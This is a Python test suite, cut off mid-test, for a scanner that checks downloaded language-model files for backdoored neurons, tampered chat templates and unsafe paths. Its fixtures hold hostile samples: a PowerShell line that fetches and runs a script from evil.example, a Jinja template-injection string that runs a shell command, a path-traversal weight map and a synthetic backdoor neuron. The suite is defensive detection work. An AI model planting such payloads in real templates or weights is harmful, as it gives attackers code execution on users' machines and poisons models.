#!/usr/bin/env python3
"""
test_lazarus_ledger_cli.py – Pytest suite for weightsentry L3 Lazarus X-Ray, L5 Trust Ledger, and CLI.

Covers:
  - L3 Lazarus X-Ray: graceful SKIPPED without mlx/numpy, missing directory, path-traversal defense,
    and full 5-feature Appendix-D math + sparse base_diff triage detection via pure-Python mock MLX.
  - L5 Trust Ledger: atomic save, load/schema validation, symlink rejection, deterministic fingerprinting,
    and drift detection (unchanged, mutated template, mutated config, vanished target, L1 blocked).
  - Unified CLI: --help, --version, pin -> verify-pin (--verify-all-pins, --resolve-llama-template,
    --model-dir, WEIGHTSENTRY_PIN_DISABLE=1 CRITICAL log), scan (JSON & human mode, exit codes 0/1/2,
    --record-ledger), verify-ledger, xray, and scan-remote (mocked L0 + real L2 static template scan).

Created: 2026-12-04
Last updated: 2026-12-04
"""

from __future__ import annotations

import json
import math
import statistics
import struct
import sys
import types
from pathlib import Path
from typing import Any, Dict, List, Tuple

import pytest

from conftest import symlink_or_skip

from weightsentry import cli, lazarus, ledger, remote
from weightsentry.types import GateError


# ---------------------------------------------------------------------------
# Pure-Python mock of `mlx.core` and `numpy` so L3 math can be unit-tested
# in zero-dependency CI environments without installing mlx/numpy.
# ---------------------------------------------------------------------------


class _FakeArray:
    """Minimal 1D/2D numeric array supporting the subset of ops used by `lazarus.py`."""

    def __init__(self, data: Any) -> None:
        if isinstance(data, _FakeArray):
            self.data = data.data
        else:
            self.data = data
        if isinstance(self.data, list) and self.data and isinstance(self.data[0], list):
            self.shape = (len(self.data), len(self.data[0]))
        elif isinstance(self.data, list):
            self.shape = (len(self.data),)
        else:
            self.shape = ()

    def astype(self, _dtype: Any) -> "_FakeArray":
        return self

    def __getitem__(self, key: Any) -> Any:
        if isinstance(key, tuple) and len(key) == 2:
            r, c = key
            if isinstance(r, slice) and isinstance(c, int):
                return _FakeArray([row[c] for row in self.data[r]])
            if isinstance(r, int) and isinstance(c, slice):
                return _FakeArray(self.data[r][c])
            return self.data[r][c]
        if isinstance(key, _FakeArray):
            # Integer index array (e.g. ranks[order])
            return _FakeArray([self.data[int(i)] for i in key.data])
        return self.data[key]

    def __setitem__(self, key: Any, value: Any) -> None:
        if isinstance(key, _FakeArray):
            vals = value.data if isinstance(value, _FakeArray) else value
            for idx, v in zip(key.data, vals):
                self.data[int(idx)] = v
        else:
            self.data[key] = value

    def __len__(self) -> int:
        return len(self.data)

    def __iter__(self):
        return iter(self.data)

    def _binary(self, other: Any, fn: Any) -> "_FakeArray":
        if isinstance(other, _FakeArray):
            if other.shape == ():
                return self._binary(float(other.data), fn)
            if self.shape == ():
                scalar = float(self.data)
                if len(other.shape) == 2:
                    return _FakeArray([[fn(scalar, b) for b in row] for row in other.data])
                return _FakeArray([fn(scalar, b) for b in other.data])
            if len(self.shape) == 2 and len(other.shape) == 2:
                if other.shape[0] == 1 and other.shape[1] == self.shape[1]:
                    return _FakeArray(
                        [[fn(a, b) for a, b in zip(row, other.data[0])] for row in self.data]
                    )
                return _FakeArray(
                    [[fn(a, b) for a, b in zip(r1, r2)] for r1, r2 in zip(self.data, other.data)]
                )
            return _FakeArray([fn(a, b) for a, b in zip(self.data, other.data)])
        scalar = float(other)
        if len(self.shape) == 2:
            return _FakeArray([[fn(a, scalar) for a in row] for row in self.data])
        if len(self.shape) == 1:
            return _FakeArray([fn(a, scalar) for a in self.data])
        return _FakeArray(fn(float(self.data), scalar))

    def __add__(self, other: Any) -> "_FakeArray":
        return self._binary(other, lambda a, b: a + b)

    def __radd__(self, other: Any) -> "_FakeArray":
        return self._binary(other, lambda a, b: b + a)

    def __sub__(self, other: Any) -> "_FakeArray":
        return self._binary(other, lambda a, b: a - b)

    def __rsub__(self, other: Any) -> "_FakeArray":
        return self._binary(other, lambda a, b: b - a)

    def __mul__(self, other: Any) -> "_FakeArray":
        return self._binary(other, lambda a, b: a * b)

    def __rmul__(self, other: Any) -> "_FakeArray":
        return self._binary(other, lambda a, b: b * a)

    def __truediv__(self, other: Any) -> "_FakeArray":
        return self._binary(other, lambda a, b: a / b)

    def __pow__(self, power: float) -> "_FakeArray":
        return self._binary(power, lambda a, b: a**b)

    def __gt__(self, other: float) -> "_FakeArray":
        return _FakeArray([1 if x > other else 0 for x in self.data])

    def __matmul__(self, other: "_FakeArray") -> "_FakeArray":
        # [V, D] @ [D] -> [V]
        return _FakeArray([sum(a * b for a, b in zip(row, other.data)) for row in self.data])

    def __float__(self) -> float:
        return float(self.data)


def _install_fake_mlx_and_numpy(
    monkeypatch: pytest.MonkeyPatch,
    shard_tensors_by_path: Dict[str, Dict[str, _FakeArray]],
) -> Dict[str, Any]:
    """Register lightweight fake `mlx`, `mlx.core`, and `numpy` modules in `sys.modules`."""
    state: Dict[str, Any] = {"default_device": None}

    fake_mx = types.ModuleType("mlx.core")
    fake_mx.cpu = "cpu"
    fake_mx.float32 = "float32"

    def _set_default_device(dev: Any) -> None:
        state["default_device"] = dev

    def _load(path_str: str) -> Dict[str, _FakeArray]:
        return dict(shard_tensors_by_path[str(Path(path_str).resolve())])

    def _eval(*_args: Any) -> None:
        return None

    def _sum(arr: _FakeArray, axis: int | None = None) -> _FakeArray:
        if axis is None:
            if len(arr.shape) == 1:
                return _FakeArray(sum(arr.data))
            return _FakeArray(sum(sum(r) for r in arr.data))
        if axis == 1:
            return _FakeArray([sum(row) for row in arr.data])
        if axis == 0:
            if len(arr.shape) == 2:
                cols = arr.shape[1]
                return _FakeArray([sum(row[c] for row in arr.data) for c in range(cols)])
            return _FakeArray(sum(arr.data))
        raise ValueError(f"Unsupported axis {axis}")

    def _mean(arr: _FakeArray, axis: int = 0, keepdims: bool = False) -> _FakeArray:
        if axis == 0 and len(arr.shape) == 2:
            rows = arr.shape[0]
            cols = arr.shape[1]
            means = [sum(row[c] for row in arr.data) / rows for c in range(cols)]
            return _FakeArray([means] if keepdims else means)
        raise ValueError("Unsupported mean axis")

    def _sqrt(arr: _FakeArray) -> _FakeArray:
        if len(arr.shape) == 0:
            return _FakeArray(math.sqrt(float(arr.data)))
        return _FakeArray([math.sqrt(x) for x in arr.data])

    fake_mx.set_default_device = _set_default_device
    fake_mx.load = _load
    fake_mx.eval = _eval
    fake_mx.sum = _sum
    fake_mx.mean = _mean
    fake_mx.sqrt = _sqrt

    fake_mlx_pkg = types.ModuleType("mlx")
    fake_mlx_pkg.core = fake_mx

    fake_np = types.ModuleType("numpy")
    fake_np.float64 = float

    def _asarray(obj: Any, dtype: Any = float) -> _FakeArray:
        if isinstance(obj, _FakeArray):
            if len(obj.shape) == 1:
                return _FakeArray([float(x) for x in obj.data])
            return obj
        return _FakeArray([float(x) for x in obj])

    def _median(arr: _FakeArray) -> float:
        return float(statistics.median(arr.data))

    def _std(arr: _FakeArray) -> float:
        m = sum(arr.data) / len(arr.data)
        return math.sqrt(sum((x - m) ** 2 for x in arr.data) / len(arr.data))

    def _abs(arr: _FakeArray) -> _FakeArray:
        return _FakeArray([abs(x) for x in arr.data])

    def _log(arr: _FakeArray) -> _FakeArray:
        return _FakeArray([math.log(x) for x in arr.data])

    def _argmax(arr: _FakeArray) -> int:
        best_i = 0
        best_v = arr.data[0]
        for i, v in enumerate(arr.data):
            if v > best_v:
                best_v = v
                best_i = i
        return best_i

    def _argsort(arr: _FakeArray) -> _FakeArray:
        return _FakeArray(sorted(range(len(arr.data)), key=lambda i: arr.data[i]))

    def _empty_like(arr: _FakeArray, dtype: Any = float) -> _FakeArray:
        return _FakeArray([0.0] * len(arr.data))

    def _arange(start: int, stop: int, dtype: Any = float) -> _FakeArray:
        return _FakeArray([float(i) for i in range(start, stop)])

    def _minimum(a: _FakeArray, b: _FakeArray) -> _FakeArray:
        return _FakeArray([min(x, y) for x, y in zip(a.data, b.data)])

    def _np_sum(arr: _FakeArray) -> float:
        return float(sum(arr.data))

    fake_np.asarray = _asarray
    fake_np.median = _median
    fake_np.std = _std
    fake_np.abs = _abs
    fake_np.log = _log
    fake_np.argmax = _argmax
    fake_np.argsort = _argsort
    fake_np.empty_like = _empty_like
    fake_np.arange = _arange
    fake_np.minimum = _minimum
    fake_np.sum = _np_sum

    monkeypatch.setitem(sys.modules, "mlx", fake_mlx_pkg)
    monkeypatch.setitem(sys.modules, "mlx.core", fake_mx)
    monkeypatch.setitem(sys.modules, "numpy", fake_np)
    return state


def _make_clean_safetensors(path: Path) -> None:
    """Create a valid minimal single-tensor .safetensors file with exact 0-byte EOF tail."""
    payload = struct.pack("<4f", 1.0, 2.0, 3.0, 4.0)
    header = json.dumps(
        {
            "model.layers.0.mlp.gate_proj.weight": {
                "dtype": "F32",
                "shape": [2, 2],
                "data_offsets": [0, len(payload)],
            }
        }
    ).encode("utf-8")
    path.write_bytes(struct.pack("<Q", len(header)) + header + payload)


# ===========================================================================
# L3 LAZARUS X-RAY TESTS
# ===========================================================================


def test_lazarus_missing_dir_returns_skipped(tmp_path: Path) -> None:
    missing = tmp_path / "does_not_exist"
    res = lazarus.run_lazarus_xray(missing)
    assert res["layer"] == "L3_LAZARUS_XRAY"
    assert res["status"] == "SKIPPED"
    assert "does not exist" in res["reason"].lower()
    assert "arXiv:2611.15118" in res["note"]


def test_lazarus_graceful_skipped_when_mlx_unavailable(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    model_dir = tmp_path / "model"
    model_dir.mkdir()
    monkeypatch.setitem(sys.modules, "mlx", None)
    monkeypatch.setitem(sys.modules, "mlx.core", None)

    res = lazarus.run_lazarus_xray(model_dir)
    assert res["layer"] == "L3_LAZARUS_XRAY"
    assert res["status"] == "SKIPPED"
    assert "mlx/numpy unavailable" in res["reason"].lower()
    assert "98.16%" in res["note"]


def test_lazarus_blocks_safetensors_index_path_traversal(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    """D12: Path traversal in model.safetensors.index.json MUST raise GateError (exit 2), never SKIPPED."""
    model_dir = tmp_path / "evil_model"
    model_dir.mkdir()
    outside = tmp_path / "outside.safetensors"
    outside.write_bytes(b"secret")
    (model_dir / "model.safetensors.index.json").write_text(
        json.dumps(
            {
                "weight_map": {
                    "model.layers.0.mlp.gate_proj.weight": "../outside.safetensors",
                }
            }
        ),
        encoding="utf-8",
    )
    _install_fake_mlx_and_numpy(monkeypatch, {})

    with pytest.raises(GateError) as exc_info:
        lazarus.run_lazarus_xray(model_dir)
    assert exc_info.value.code == "LAZARUS_PATH_ESCAPE"

    rc = cli.main(["xray", str(model_dir), "--json"])
    assert rc == 2
    payload = json.loads(capsys.readouterr().out)
    assert payload["error_code"] == "LAZARUS_PATH_ESCAPE"


def test_lazarus_d12_top_level_symlink_rejected_and_load_error_handled(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """D12: Reject symlinked top-level config.json / model.safetensors and handle mx.load errors cleanly."""
    outside_cfg = tmp_path / "outside_config.json"
    outside_cfg.write_text("{}", encoding="utf-8")
    outside_st = tmp_path / "outside.safetensors"
    _make_clean_safetensors(outside_st)

    _install_fake_mlx_and_numpy(monkeypatch, {})

    # 1. Symlinked config.json -> LAZARUS_PATH_ESCAPE
    m_cfg = tmp_path / "m_cfg_sym"
    m_cfg.mkdir()
    symlink_or_skip(m_cfg / "config.json", outside_cfg)
    _make_clean_safetensors(m_cfg / "model.safetensors")
    with pytest.raises(GateError) as exc_cfg:
        lazarus.run_lazarus_xray(m_cfg)
    assert exc_cfg.value.code == "LAZARUS_PATH_ESCAPE"

    # 2. Symlinked model.safetensors -> LAZARUS_PATH_ESCAPE
    m_st = tmp_path / "m_st_sym"
    m_st.mkdir()
    symlink_or_skip(m_st / "model.safetensors", outside_st)
    with pytest.raises(GateError) as exc_st:
        lazarus.run_lazarus_xray(m_st)
    assert exc_st.value.code == "LAZARUS_PATH_ESCAPE"

    # 3. Corrupt shard causing mx.load failure -> clean SKIPPED (no uncaught crash)
    m_corrupt = tmp_path / "m_corrupt"
    m_corrupt.mkdir()
    shard = m_corrupt / "model-00001.safetensors"
    shard.write_bytes(b"corrupt")
    (m_corrupt / "model.safetensors.index.json").write_text(
        json.dumps(
            {
                "weight_map": {
                    "model.layers.0.mlp.gate_proj.weight": "model-00001.safetensors",
                    "model.layers.0.mlp.up_proj.weight": "model-00001.safetensors",
                    "model.layers.0.mlp.down_proj.weight": "model-00001.safetensors",
                }
            }
        ),
        encoding="utf-8",
    )
    res_corrupt = lazarus.run_lazarus_xray(m_corrupt)
    assert res_corrupt["status"] == "SKIPPED"
    assert "Failed to load or dequantize" in res_corrupt["reason"]


def test_lazarus_mocked_mlx_computes_all_5_features_and_triage_and_base_diff(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    cand_dir = tmp_path / "candidate_mlx"
    base_dir = tmp_path / "official_base_mlx"
    cand_dir.mkdir()
    base_dir.mkdir()

    cand_shard = cand_dir / "model-00001.safetensors"
    base_shard = base_dir / "model-00001.safetensors"
    cand_shard.write_bytes(b"placeholder")
    base_shard.write_bytes(b"placeholder")

    wmap = {
        "model.layers.3.mlp.gate_proj.weight": "model-00001.safetensors",
        "model.layers.3.mlp.up_proj.weight": "model-00001.safetensors",
        "model.layers.3.mlp.down_proj.weight": "model-00001.safetensors",
        "model.norm.weight": "model-00001.safetensors",
        "lm_head.weight": "model-00001.safetensors",
    }
    for d in (cand_dir, base_dir):
        (d / "model.safetensors.index.json").write_text(
            json.dumps({"weight_map": wmap}), encoding="utf-8"
        )
        (d / "config.json").write_text(json.dumps({"hidden_size": 4}), encoding="utf-8")

    # Build 12 normal neurons + 1 extreme tied SwiGLU sleeper neuron at index 0
    n_neurons = 13
    base_wg = [[0.2, -0.1, 0.15, -0.05] for _ in range(n_neurons)]
    base_wu = [[-0.1, 0.2, -0.05, 0.15] for _ in range(n_neurons)]
    # down_proj is [D, N] = [4, 13]
    base_wd = [[0.15 + 0.005 * (j % 3) for j in range(n_neurons)] for _ in range(4)]

    cand_wg = [list(r) for r in base_wg]
    cand_wu = [list(r) for r in base_wu]
    cand_wd = [list(r) for r in base_wd]

    # Inject classic Lazarus signature into neuron 0: aligned wg==wu and huge wd aligned with lm_head[2]
    cand_wg[0] = [5.0, 5.0, 5.0, 5.0]
    cand_wu[0] = [5.0, 5.0, 5.0, 5.0]
    for r_idx, val in enumerate([12.0, -2.0, 1.0, 0.5]):
        cand_wd[r_idx][0] = val

    lm_head = [
        [-1.0, 1.0, -1.0, 1.0],
        [0.0, -2.0, 2.0, -1.0],
        [10.0, -1.5, 0.8, 0.4],  # strongly aligned with cand_wd[:, 0]
        [-2.0, -2.0, 1.0, 1.0],
    ]
    norm_w = [1.0, 1.0, 1.0, 1.0]

    state = _install_fake_mlx_and_numpy(
        monkeypatch,
        {
            str(cand_shard.resolve()): {
                "model.layers.3.mlp.gate_proj.weight": _FakeArray(cand_wg),
                "model.layers.3.mlp.up_proj.weight": _FakeArray(cand_wu),
                "model.layers.3.mlp.down_proj.weight": _FakeArray(cand_wd),
                "model.norm.weight": _FakeArray(norm_w),
                "lm_head.weight": _FakeArray(lm_head),
            },
            str(base_shard.resolve()): {
                "model.layers.3.mlp.gate_proj.weight": _FakeArray(base_wg),
                "model.layers.3.mlp.up_proj.weight": _FakeArray(base_wu),
                "model.layers.3.mlp.down_proj.weight": _FakeArray(base_wd),
            },
        },
    )

    res = lazarus.run_lazarus_xray(cand_dir, base_model_dir=base_dir)
    assert state["default_device"] == "cpu"
    assert res["status"] == "TRIAGE_REVIEW"
    assert res["last_swiglu_layer"] == 3
    assert res["n_dag"] == 0
    feats = res["features"]
    for key in (
        "F1_gate_up_cos_nd",
        "F2_token_align_cos_nd",
        "F3_write_mag_z_nd",
        "F4_three_proj_abs_max_z",
        "F4_three_proj_pos_max_z",
        "F5_rank_agreement_max",
    ):
        assert key in feats and feats[key] is not None
    assert feats["F1_gate_up_cos_nd"] > 0.99
    assert feats["F2_top_token_id"] == 2
    assert res["base_diff"]["changed_neurons_gt_1e3"] == 1
    assert any("Sparse last-layer edit" in r for r in res["triage_reasons"])


# ===========================================================================
# L5 TRUST LEDGER TESTS
# ===========================================================================


def test_ledger_atomic_save_load_and_symlink_rejection(tmp_path: Path) -> None:
    ledger_path = tmp_path / "trust_ledger.json"
    empty = ledger.load_ledger(ledger_path)
    assert empty == {"schema_version": 1, "models": {}}

    ledger.save_ledger_entry(
        ledger_path,
        model_key="demo-model",
        entry={"target_path": "/tmp/demo", "fingerprint": {"template_sha256": {}}},
    )
    loaded = ledger.load_ledger(ledger_path)
    assert "demo-model" in loaded["models"]
    assert "updated_at" in loaded
    # Confirm no leftover .tmp files remain after atomic replace
    leftover_tmps = list(tmp_path.glob("*.tmp"))
    assert leftover_tmps == []

    # Symlink rejection (security invariant)
    sym = tmp_path / "symlink_ledger.json"
    symlink_or_skip(sym, ledger_path)
    with pytest.raises(GateError) as exc_info:
        ledger.load_ledger(sym)
    assert exc_info.value.code == "LEDGER_SYMLINK_FORBIDDEN"

    with pytest.raises(GateError) as exc_info2:
        ledger.save_ledger_entry(sym, model_key="x", entry={})
    assert exc_info2.value.code == "LEDGER_SYMLINK_FORBIDDEN"


def test_ledger_drift_detection_clean_mutated_and_missing(tmp_path: Path) -> None:
    model_dir = tmp_path / "clean_model"
    model_dir.mkdir()
    _make_clean_safetensors(model_dir / "model.safetensors")
    (model_dir / "config.json").write_text(json.dumps({"model_type": "qwen3"}), encoding="utf-8")
    (model_dir / "chat_template.jinja").write_text("{{ messages[0].content }}", encoding="utf-8")

    fp = ledger.fingerprint_target(
        model_dir, {"chat_template.jinja": "{{ messages[0].content }}"}
    )
    ledger_path = tmp_path / "trust_ledger.json"
    ledger.save_ledger_entry(
        ledger_path,
        model_key="clean_model",
        entry={"target_path": str(model_dir), "fingerprint": fp},
    )

    # 1) Happy path: untouched model -> PASS
    res_clean = ledger.verify_ledger_drift(ledger_path)
    assert res_clean["status"] == "PASS"
    assert res_clean["drift_count"] == 0

    # 2) Mutate chat_template.jinja -> DRIFT_DETECTED
    (model_dir / "chat_template.jinja").write_text("{{ messages[0].content }} EVIL", encoding="utf-8")
    res_tpl_drift = ledger.verify_ledger_drift(ledger_path)
    assert res_tpl_drift["status"] == "DRIFT_DETECTED"
    assert "template_sha256_changed" in res_tpl_drift["results"][0]["diffs"]

    # 3) Mutate config.json -> config_sha256_changed
    (model_dir / "config.json").write_text(json.dumps({"model_type": "tampered"}), encoding="utf-8")
    res_cfg_drift = ledger.verify_ledger_drift(ledger_path)
    assert "config_sha256_changed" in res_cfg_drift["results"][0]["diffs"]

    # 4) Delete model directory -> MISSING
    for child in list(model_dir.iterdir()):
        child.unlink()
    model_dir.rmdir()
    res_missing = ledger.verify_ledger_drift(ledger_path)
    assert res_missing["status"] == "DRIFT_DETECTED"
    assert res_missing["results"][0]["status"] == "MISSING"


# ===========================================================================
# UNIFIED CLI TESTS
# ===========================================================================


def test_cli_help_and_version(capsys: pytest.CaptureFixture[str]) -> None:
    with pytest.raises(SystemExit) as exc_help:
        cli.main(["--help"])
    assert exc_help.value.code == 0
    out_help = capsys.readouterr().out
    for subcmd in ("scan", "scan-remote", "pin", "verify-pin", "verify-ledger", "xray"):
        assert subcmd in out_help

    with pytest.raises(SystemExit) as exc_ver:
        cli.main(["--version"])
    assert exc_ver.value.code == 0
    from weightsentry._version import __version__

    assert __version__ == "0.2.0"
    assert f"weightsentry {__version__}" in capsys.readouterr().out


def test_cli_pin_and_verify_pin_end_to_end(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    trusted_dir = tmp_path / "trusted_templates"
    src_jinja = tmp_path / "official.jinja"
    tpl_body = "{% for m in messages %}{{ m.role }}: {{ m.content }}\n{% endfor %}"
    src_jinja.write_text(tpl_body, encoding="utf-8")

    # 1) pin (--json)
    rc_pin = cli.main(
        [
            "pin",
            str(src_jinja),
            "--family",
            "qwen3_official",
            "--trusted-dir",
            str(trusted_dir),
            "--provenance",
            "official-release@1234567",
            "--json",
        ]
    )
    assert rc_pin == 0
    pin_out = json.loads(capsys.readouterr().out)
    assert pin_out["ok"] is True
    assert pin_out["family"] == "qwen3_official"
    pinned_path = Path(pin_out["path"])
    assert pinned_path.is_file()

    # 2) verify-pin --verify-all-pins (--json)
    rc_all = cli.main(
        ["verify-pin", "--verify-all-pins", "--trusted-dir", str(trusted_dir), "--json"]
    )
    assert rc_all == 0
    all_out = json.loads(capsys.readouterr().out)
    assert all_out["ok"] is True
    assert len(all_out["templates"]) == 1
    assert all_out["templates"][0]["family"] == "qwen3_official"

    # 3) verify-pin --resolve-llama-template (human mode -> ONLY exact absolute path on stdout!)
    rc_res = cli.main(
        [
            "verify-pin",
            "--family",
            "qwen3_official",
            "--resolve-llama-template",
            "--trusted-dir",
            str(trusted_dir),
        ]
    )
    assert rc_res == 0
    resolved_stdout = capsys.readouterr().out.strip()
    assert Path(resolved_stdout) == pinned_path

    # 4) verify-pin --model-dir (PASS when matching, BLOCKED=2 when tampered)
    model_dir = tmp_path / "model_a"
    model_dir.mkdir()
    (model_dir / "chat_template.jinja").write_text(tpl_body, encoding="utf-8")
    rc_mdir_ok = cli.main(
        [
            "verify-pin",
            "--family",
            "qwen3_official",
            "--model-dir",
            str(model_dir),
            "--trusted-dir",
            str(trusted_dir),
            "--json",
        ]
    )
    assert rc_mdir_ok == 0
    assert json.loads(capsys.readouterr().out)["ok"] is True

    # Tamper template -> exit 2 fail-closed
    (model_dir / "chat_template.jinja").write_text(tpl_body + " INJECTED", encoding="utf-8")
    rc_mdir_bad = cli.main(
        [
            "verify-pin",
            "--family",
            "qwen3_official",
            "--model-dir",
            str(model_dir),
            "--trusted-dir",
            str(trusted_dir),
            "--json",
        ]
    )
    assert rc_mdir_bad == 2
    bad_payload = json.loads(capsys.readouterr().out)
    assert bad_payload["ok"] is False
    assert bad_payload["error_code"] == "TEMPLATE_SHA_MISMATCH"

    # 5) WEIGHTSENTRY_PIN_DISABLE=1 honors bypass ONLY with loud CRITICAL structured stderr log
    monkeypatch.setenv("WEIGHTSENTRY_PIN_DISABLE", "1")
    rc_bypass = cli.main(
        [
            "verify-pin",
            "--family",
            "qwen3_official",
            "--model-dir",
            str(model_dir),
            "--trusted-dir",
            str(trusted_dir),
            "--json",
        ]
    )
    assert rc_bypass == 0
    captured = capsys.readouterr()
    assert json.loads(captured.out)["bypassed"] is True
    stderr_records = [json.loads(line) for line in captured.err.strip().splitlines() if line.strip()]
    assert any(rec["level"] == "CRITICAL" and "WEIGHTSENTRY_PIN_DISABLE" in rec["message"] for rec in stderr_records)


def test_cli_scan_exit_codes_0_1_2_and_json_vs_human_and_ledger(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    baseline_tpl = "{% for m in messages %}{{ m.role }}: {{ m.content }}{% endfor %}"
    baseline_file = tmp_path / "official.jinja"
    baseline_file.write_text(baseline_tpl, encoding="utf-8")
    ledger_path = tmp_path / "trust_ledger.json"

    # Case A: PASS (exit 0) + --record-ledger + --json (strictly JSON-only stdout)
    model_pass = tmp_path / "model_pass"
    model_pass.mkdir()
    _make_clean_safetensors(model_pass / "model.safetensors")
    (model_pass / "config.json").write_text(json.dumps({"model_type": "qwen3"}), encoding="utf-8")
    (model_pass / "chat_template.jinja").write_text(baseline_tpl, encoding="utf-8")

    rc0 = cli.main(
        [
            "scan",
            str(model_pass),
            "--baseline-file",
            str(baseline_file),
            "--record-ledger",
            "--ledger",
            str(ledger_path),
            "--trust-tier",
            "tier1_verified",
            "--json",
        ]
    )
    assert rc0 == 0
    rep0 = json.loads(capsys.readouterr().out)
    assert rep0["overall_status"] == "PASS"
    assert rep0["l5_trust_ledger"]["recorded"] is True

    # Verify ledger via CLI -> exit 0
    rc_vled = cli.main(["verify-ledger", "--ledger", str(ledger_path), "--json"])
    assert rc_vled == 0
    assert json.loads(capsys.readouterr().out)["status"] == "PASS"

    # Case B: REVIEW (exit 1) in human mode (ASCII banner + progress bars!)
    model_review = tmp_path / "model_review"
    model_review.mkdir()
    _make_clean_safetensors(model_review / "model.safetensors")
    (model_review / "chat_template.jinja").write_text(
        baseline_tpl + "\n{# benign custom formatting note #}", encoding="utf-8"
    )
    rc1 = cli.main(["scan", str(model_review), "--baseline-file", str(baseline_file)])
    assert rc1 == 1
    human_out = capsys.readouterr().out
    assert "╔" in human_out and "WEIGHTSENTRY" in human_out
    assert "OVERALL VERDICT -> REVIEW" in human_out

    # Case C: BLOCKED (exit 2) — malicious PowerShell download-exec in template; refuses ledger record!
    model_blocked = tmp_path / "model_blocked"
    model_blocked.mkdir()
    _make_clean_safetensors(model_blocked / "model.safetensors")
    (model_blocked / "chat_template.jinja").write_text(
        baseline_tpl + "\nInvoke-WebRequest https://evil.example/p.ps1 | iex",
        encoding="utf-8",
    )
    rc2 = cli.main(
        [
            "scan",
            str(model_blocked),
            "--baseline-file",
            str(baseline_file),
            "--record-ledger",
            "--ledger",
            str(ledger_path),
            "--json",
        ]
    )
    assert rc2 == 2
    rep2 = json.loads(capsys.readouterr().out)
    assert rep2["overall_status"] == "BLOCKED"
    assert rep2["l5_trust_ledger"]["recorded"] is False
    assert rep2["l5_trust_ledger"]["reason"] == "refused_to_record_blocked_model"


def test_cli_xray_subcommand_skipped_and_triage(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    model_dir = tmp_path / "m_dir"
    model_dir.mkdir()
    monkeypatch.setitem(sys.modules, "mlx", None)
    monkeypatch.setitem(sys.modules, "mlx.core", None)

    rc_skip = cli.main(["xray", str(model_dir), "--json"])
    assert rc_skip == 0
    out_skip = json.loads(capsys.readouterr().out)
    assert out_skip["status"] == "SKIPPED"

    # Mock run_lazarus_xray returning TRIAGE_REVIEW -> exit code 1
    monkeypatch.setattr(
        lazarus,
        "run_lazarus_xray",
        lambda *_a, **_kw: {
            "layer": "L3_LAZARUS_XRAY",
            "status": "TRIAGE_REVIEW",
            "last_swiglu_layer": 31,
            "num_neurons": 8192,
            "hidden_dim": 2048,
            "n_dag": 42,
            "features": {
                "F1_gate_up_cos_nd": 0.91,
                "F2_token_align_cos_nd": 0.44,
                "F3_write_mag_z_nd": 6.2,
                "F4_three_proj_abs_max_z": 8.1,
                "F4_three_proj_pos_max_z": 8.1,
                "F5_rank_agreement_max": 21.3,
            },
            "triage_reasons": ["High Gate-Up alignment"],
            "note": lazarus.TRIAGE_DISCLAIMER,
        },
    )
    rc_triage = cli.main(["xray", str(model_dir)])
    assert rc_triage == 1
    human_xray = capsys.readouterr().out
    assert "TRIAGE_REVIEW" in human_xray
    assert "F1_gate_up_cos_nd" in human_xray


def test_cli_scan_remote_runs_l2_static_on_extracted_templates(
    capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    clean_tpl = "{% for m in messages %}{{ m.content }}{% endfor %}"
    # 1) Clean remote GGUF + clean template, no baseline -> REVIEW (exit 1): static rules alone
    #    cannot prove a template clean (S2, same rule as local `scan`).
    monkeypatch.setattr(
        remote,
        "scan_hf_repo_ggufs",
        lambda repo_id, **_kw: {
            "layer": "L0_REMOTE_HF_GGUF",
            "repo_id": repo_id,
            "status": "PASS",
            "findings": [],
            "extracted_templates": {
                "model-q4.gguf:tokenizer.chat_template": clean_tpl
            },
        },
    )
    rc_nb = cli.main(["scan-remote", "org/clean-gguf", "--json"])
    assert rc_nb == 1
    rep_nb = json.loads(capsys.readouterr().out)
    assert rep_nb["overall_status"] == "REVIEW"
    assert rep_nb["l2_static_templates"]["templates_scanned"] == 1
    assert rep_nb["l2_static_templates"]["templates"][0]["status"] == "REVIEW_NO_BASELINE"

    # 1b) Same template, identical official baseline -> PASS (exit 0)
    base = tmp_path / "official.jinja"
    base.write_text(clean_tpl, encoding="utf-8")
    rc_ok = cli.main(["scan-remote", "org/clean-gguf", "--baseline-file", str(base), "--json"])
    assert rc_ok == 0
    rep_ok = json.loads(capsys.readouterr().out)
    assert rep_ok["overall_status"] == "PASS"
    assert rep_ok["l2_static_templates"]["status"] == "PASS"
    assert rep_ok["l2_static_templates"]["templates"][0]["status"] == "PASS_IDENTICAL"

    # 2) Clean remote L0 container, BUT malicious template payload -> BLOCKED (exit 2) via L2 static scan!
    monkeypatch.setattr(
        remote,
        "scan_hf_repo_ggufs",
        lambda repo_id, **_kw: {
            "layer": "L0_REMOTE_HF_GGUF",
            "repo_id": repo_id,
            "status": "PASS",
            "findings": [],
            "extracted_templates": {
                "model-q4.gguf:tokenizer.chat_template": (
                    "{{ cycler.__init__.__globals__.os.popen('id').read() }}"
                )
            },
        },
    )
    rc_bad = cli.main(["scan-remote", "org/poisoned-gguf", "--json"])
    assert rc_bad == 2
    rep_bad = json.loads(capsys.readouterr().out)
    assert rep_bad["overall_status"] == "BLOCKED"
    assert rep_bad["l2_static_templates"]["status"] == "BLOCKED"
    assert len(rep_bad["l2_static_templates"]["templates"][0]["findings"]) >= 1

    # 3) Invalid --hf-token-env name -> fail-closed exit 2
    rc_bad_env = cli.main(["scan-remote", "org/clean-gguf", "--hf-token-env", "BAD;ENV", "--json"])
    assert rc_bad_env == 2
    assert json.loads(capsys.readouterr().out)["error_code"] == "INVALID_ENV_VAR_NAME"


# ===========================================================================
# CLUSTER 3 REGRESSION TESTS (D5-cli, D7, D15-cli/ledger)
# ===========================================================================


def test_ledger_d7_sharded_weights_status_regression_and_key_disambiguation(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """D7: Fingerprint sharded safetensors & dir GGUFs, catch PASS->REVIEW regressions, disambiguate model_key."""
    model_dir = tmp_path / "sharded_model"
    model_dir.mkdir()
    shard1 = model_dir / "model-00001-of-00002.safetensors"
